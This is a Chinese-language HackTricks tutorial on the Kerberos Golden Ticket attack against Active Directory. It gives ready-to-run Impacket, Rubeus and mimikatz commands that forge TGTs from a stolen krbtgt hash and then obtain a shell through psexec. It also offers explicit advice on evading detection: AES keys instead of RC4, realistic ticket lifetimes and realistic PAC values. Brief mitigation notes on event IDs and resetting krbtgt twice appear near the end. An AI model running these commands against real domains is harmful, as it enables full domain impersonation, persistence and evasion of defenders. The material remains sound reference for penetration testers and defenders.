# <span class="translation-source-anchor" id="golden-ticket"></span>黄金票据

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="golden-ticket-1"></span>黄金票据

**黄金票据**攻击是指利用 **Active Directory (AD) 的 krbtgt 账户的 NTLM 哈希**，**创建一个可冒充任意用户的有效票据授予票据 (TGT)**。这种技术尤其有利，因为它**能够以被冒充用户的身份访问**域内的任何服务或机器。务必记住，**krbtgt 账户的凭据永远不会自动更新**。<sup>[[1]](#references)</sup>

要**获取 krbtgt 账户的 NTLM 哈希**，可以采用多种方法。可以从域内任意域控制器 (DC) 上的 **Local Security Authority Subsystem Service (LSASS) 进程**或 **NT Directory Services (NTDS.dit) 文件**中提取。此外，**执行 DCsync 攻击**也是获取该 NTLM 哈希的一种方法，可以使用 Mimikatz 中的 **lsadump::dcsync 模块**或 Impacket 的 **secretsdump.py 脚本**等工具来完成。需要强调的是，执行这些操作**通常需要域管理员权限或同等级别的访问权限**。<sup>[[2]](#references)</sup>

虽然 NTLM 哈希也可用于此目的，但出于行动安全考虑，**强烈建议**使用高级加密标准（AES）Kerberos 密钥（AES128 和 AES256）**伪造票据**。这一点在现代域中更为重要，因为 **RC4 的使用正被逐步淘汰**，在 Kerberos 遥测数据中会显得更加突出。<sup>[[5]](#references)</sup>

```bash:From Linux
python ticketer.py -nthash 25b2076cda3bfd6209161a6c78a69c1c -domain-sid S-1-5-21-1339291983-1349129144-367733775 -domain jurassic.park stegosaurus
export KRB5CCNAME=/root/impacket-examples/stegosaurus.ccache
python psexec.py jurassic.park/stegosaurus@lab-wdc02.jurassic.park -k -no-pass
```

```bash:From Windows
# Rubeus
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
.\Rubeus.exe golden /rc4:<krbtgt_hash> /domain:<child_domain> /sid:<child_domain_sid> /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

# Example
.\Rubeus.exe golden /rc4:25b2076cda3bfd6209161a6c78a69c1c /domain:jurassic.park /sid:S-1-5-21-1339291983-1349129144-367733775 /user:stegosaurus /ptt /ldap /nowrap

#mimikatz
kerberos::golden /User:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt
.\Rubeus.exe ptt /ticket:ticket.kirbi
klist #List tickets in memory

# Example using aes key
kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /aes256:430b2fdb13cc820d73ecf123dddd4c9d76425d4c2156b89ac551efb9d591a439 /ticket:golden.kirbi
```

### <span class="translation-source-anchor" id="现代-ticket-crafting-注意事项"></span><span class="translation-source-anchor" id="modern-ticket-crafting-notes"></span>现代票据伪造注意事项

如果条件允许，**先查询 LDAP 和 SYSVOL**，再使用真实的域策略和用户 PAC 值伪造票据，而不是手动编造这些值：<sup>[[4]](#references)</sup>

```bash
Rubeus.exe golden /aes256:<krbtgt_aes256> /user:<username> /ldap /printcmd /nowrap
```

- `/ldap` 向 DC 查询用户、组、NetBIOS 和策略数据，用于构建更贴近真实情况的 PAC。
- `/printcmd` 打印一条包含检索到的 PAC 字段的离线命令行。如果之后想在不再次访问 LDAP 的情况下伪造相同的票据，这会很有用。
- `/extendedupndns` 添加较新的 `UpnDns` PAC 元素，其中包含 `samAccountName` 和账户 SID。
- `/oldpac` 移除较新的 `Requestor` 和 `Attributes` PAC 缓冲区；这主要用于针对旧版环境进行兼容性测试，而不是作为默认操作手法。

在 Linux 上，较新版本的 Impacket 还支持添加较新的 PAC 结构，并设置合理的有效期：

```bash
python3 ticketer.py -aesKey <krbtgt_aes256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -user-id 500 -groups 512,513,518,519 -duration 10 \
  -extra-pac administrator
```

- `-duration` 的单位是 **小时**。默认值是 **10 年**，这很容易引起注意。
- `-extra-pac` 会添加较新的 `UPN_DNS` PAC 信息。
- `-old-pac` 会强制使用旧版 PAC 布局。
- 当 PAC 需要额外的 SID 时，`-extra-sid` 很有用（例如，在子域到父域的提权场景中，详见 [SID 历史注入](sid-history-injection.md)）。

**一旦**你**注入了黄金票据**，就可以访问共享文件 **(C$)**，并执行服务和 WMI 操作，因此可以使用 **psexec** 或 **wmiexec** 获取 shell（似乎无法通过 winrm 获取 shell）。

### <span class="translation-source-anchor" id="bypassing-common-detections"></span>绕过常见检测

检测黄金票据最常见的方法是**检查网络中的 Kerberos 流量**。默认情况下，Mimikatz **将 TGT 的有效期设为 10 年**，这会使使用该 TGT 发起的后续 TGS 请求显得异常。

`Lifetime : 3/11/2021 12:39:57 PM ; 3/9/2031 12:39:57 PM ; 3/9/2031 12:39:57 PM`

使用 `/startoffset`、`/endin` 和 `/renewmax` 参数分别控制起始时间偏移、有效期和最大续期时间（单位均为分钟）。

```
Get-DomainPolicy | select -expand KerberosPolicy
```

遗憾的是，TGT 的有效期不会记录在 4769 事件中，因此你无法在 Windows 事件日志中找到这一信息。不过，你可以关联分析的是 **出现 4769 事件，却没有先前的 4768 事件**。**没有 TGT 就不可能请求 TGS**；如果没有 TGT 签发记录，我们就可以推断它是离线伪造的。

在 **较新的 Windows 版本** 中，事件 ID **4768** 和 **4769** 还能提供更完善的 **加密类型遥测数据**。如果域中的 `krbtgt`、客户端和服务都已经有 AES 密钥，那么使用 **RC4 (`0x17`)** 的伪造 TGT/TGS 会比几年前更容易被发现。这也是优先使用 **基于 AES 的 Golden Ticket**，并尽可能贴合域内正常 Kerberos 策略的又一个原因。

另一个 OPSEC 问题是 **PAC 的真实性**。如果票据包含不可能存在的组成员关系、缺少较新的 PAC 缓冲区，或其账户元数据与 LDAP 不符，那么防御者在对照 AD 数据验证 PAC 内容时，就更容易发现这些票据。如果你需要一个看起来确实由 DC 签发的 TGT，请参阅：

{{#ref}}
diamond-ticket.md
{{#endref}}

持久化还存在 **环境限制**。`krbtgt` 账户保留 **2 个历史密码**，因此，如果伪造的 TGT 是用上一个密钥签名的，它在 **第一次** 重置 `krbtgt` 后仍可能有效。这就是防御者通过 **重置 `krbtgt` 两次**，并在两次重置之间至少等待该域的最大票据有效期，来使 Golden Ticket 失效的原因。<sup>[[3]](#references)</sup>

要 **绕过这种检测**，请查看 Diamond Ticket。

### <span class="translation-source-anchor" id="mitigation"></span>缓解措施

- 4624：账户登录
- 4672：管理员登录
- `Get-WinEvent -FilterHashtable @{Logname='Security';ID=4672} -MaxEvents 1 | Format-List –Property`

防御者还可以采取一些其他小措施，例如 **针对敏感用户的 4769 事件设置告警**，这些用户包括默认的域管理员账户；以及在通常签发 AES 票据的域中，针对 **`krbtgt` 使用 RC4 的情况** 设置告警。<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Kerberos（二）：如何攻击 Kerberos？](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [Kerberos：Golden Ticket](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-golden-tickets)
- [3] [AD 林恢复：重置 krbtgt 密码 | Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- [4] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [5] [Microsoft：如何管理 Kerberos KDC 在签发服务账户票据时使用 RC4（CVE-2026-20833）](https://support.microsoft.com/en-us/topic/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2026-20833-1ebcda33-720a-4da8-93c1-b0496e1910dc)

{{#include ../../banners/hacktricks-training.md}}
